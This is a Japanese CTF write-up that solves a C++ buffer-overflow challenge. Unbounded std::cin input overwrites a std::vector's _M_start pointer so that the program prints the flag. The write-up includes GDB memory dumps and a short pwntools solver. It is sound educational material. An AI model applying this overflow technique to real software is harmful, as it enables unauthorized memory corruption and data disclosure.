# c++ pwn: struct vector

C++はあまり詳しくないけどなんとか解けました。

## 問題

抽象化された世界へようこそ!

```cpp
char buf[0x10];
std::vector<char> v = {'g','o','a','t'};
char flag[0x40];

int main(void) {
    FILE *f = fopen("flag.txt", "r");
    if (!f || !fgets(flag, sizeof(flag), f)) {
        std::cout << "open flag.txt failed. please open a ticket";
        exit(1);
    }

    std::cin >> buf;
    std::cout << v.data() << '\n';
}
```

## 概要

最初に グローバル変数`flag`にフラグが読み込まれます。

次に、グローバル変数`buf`に入力することができます。

最後に、グローバル変数`v`のデータ部`v.data()`（初期値は`"goat"`）が文字列として出力されます。

以上です。フラグを出力する処理はありません。どうすればいいのでしょうか？

## 方針

BOFを使って`std::vector<char>`の内部構造を書き換える。

## 解法

`buf`の入力部分
```cpp
    std::cin >> buf;
```
はいくらでも入力できるので、BOF(Buffer OverFlow)が狙えそうです。

最初は、`v`の領域を踏み越えて`flag`までつなげれば`v`を出力するときに一緒に`flag`も出るのかなと考えました。

しかしそれではダメです。終端にNULLバイトが打ち込まれるのでそこで止まってしまいます。

それよりも、`v`の型の`std::vector<char>`が気になりますね。

問題タイトルにvectorが入っていることからも、重要な要素なのでしょう。

調べてみることにしました。

すると、GCCの標準ライブラリ`libstdc++`の中で定義されていて、`std::vector<char>`は次の3つのポインタをもち、実データは別の場所に保管されていることがわかりました。

- _M_start: 実データ領域開始位置
- _M_finish: 実データ領域終了位置
- _M_end_of_storage: 確保済み領域終了位置

実際にそうなっているか調査してみます。

まずはグローバル変数のアドレスを確認します。（-no-pieなので固定のはず。）

```
$ nm chal | grep -E 'B buf|B v|B flag'
0000000000404340 B buf
0000000000404380 B flag
0000000000404350 B v
```

次に、GDBでmain関数終了直前の`0x4013c6`にブレイクポイントを仕掛けて実行してみます。

```
(gdb) b *0x4013c6
Breakpoint 1 at 0x4013c6
(gdb) r
Baumroll1234
goat

Breakpoint 1, 0x00000000004013c6 in main ()
(gdb) p &buf
$1 = (<data variable, no debug info> *) 0x404340 <buf>
(gdb) p &v
$2 = (<data variable, no debug info> *) 0x404350 <v>
(gdb) p &flag
$3 = (<data variable, no debug info> *) 0x404380 <flag>
```

`buf`, `v`, `flag`の配置については先ほど確認した通りで間違いなさそうです。

※いつもはローカル変数なので変数名による確認ができませんが、今回はグローバル変数なのでシンボル情報が残っていて確認できるのですね。

このあたりの内容を確認してみます。
```
(gdb) x/10gx &buf
0x404340 <buf>: 0x6c6c6f726d756142      0x0000000034333231
0x404350 <v>:   0x00000000004172b0      0x00000000004172b4
0x404360 <v+16>:        0x00000000004172b4      0x0000000000000000
0x404370:       0x0000000000000000      0x0000000000000000
0x404380 <flag>:        0x527b616361706c41      0x7d44455443414445
```

`buf`に入力した`"Baumroll1234"`が、`flag`には`"Alpaca{REDACTED}"`がちゃんと入っていますね。

| |0|1|2|3|4|5|6|7|8|9|a|b|c|d|e|f|
|-|-|-|-|-|-|-|-|-|-|-|-|-|-|-|-|-|
|20|SP|!|"|#|$|%|&|'|(|)|*|+|,|-|.|/|
|30|0|1|2|3|4|5|6|7|8|9|:|;|<|=|>|?|
|40|@|A|B|C|D|E|F|G|H|I|J|K|L|M|N|O|
|50|P|Q|R|S|T|U|V|W|X|Y|Z| [ | \\ | ] | ^ | _ |
|60|`|a|b|c|d|e|f|g|h|i|j|k|l|m|n|o|
|70|p|q|r|s|t|u|v|w|x|y|z| { | \| | } | ~ |DEL|

`v`のうち、2段目左の`0x4172b0`が`_M_start`でしょうか。その位置を表示してみます。

```
(gdb) x/gx 0x4172b0
0x4172b0:       0x0000000074616f67
```

ちゃんと`"goat"`が入っていることが確認できました。

というわけで、この`_M_start`を`flag`のアドレスで書き換えてしまえば、`std::cout << v.data() << '\n';`で出力するときに`"goat"`の代わりにフラグが出力されます。

そのために送るペイロードは、
```
ダミー(16) + `flag`のアドレス(8)
```
です。

## ソルバー

```py
from pwn import *

HOST, PORT = "localhost", 1337
#HOST, PORT = "34.170.146.252", 21438
p = remote(HOST, PORT)

payload = b"A" * 16 + p64(0x404380)
p.sendline(payload)
print(p.recvline())
```
```
b'Alpaca{REDACTED}\n'
```

※厳密にいえばこの方法だと`_M_finish`まで書き換えてしまいますが、この問題についていえば`_M_finish`は使われないのでこれで大丈夫です。
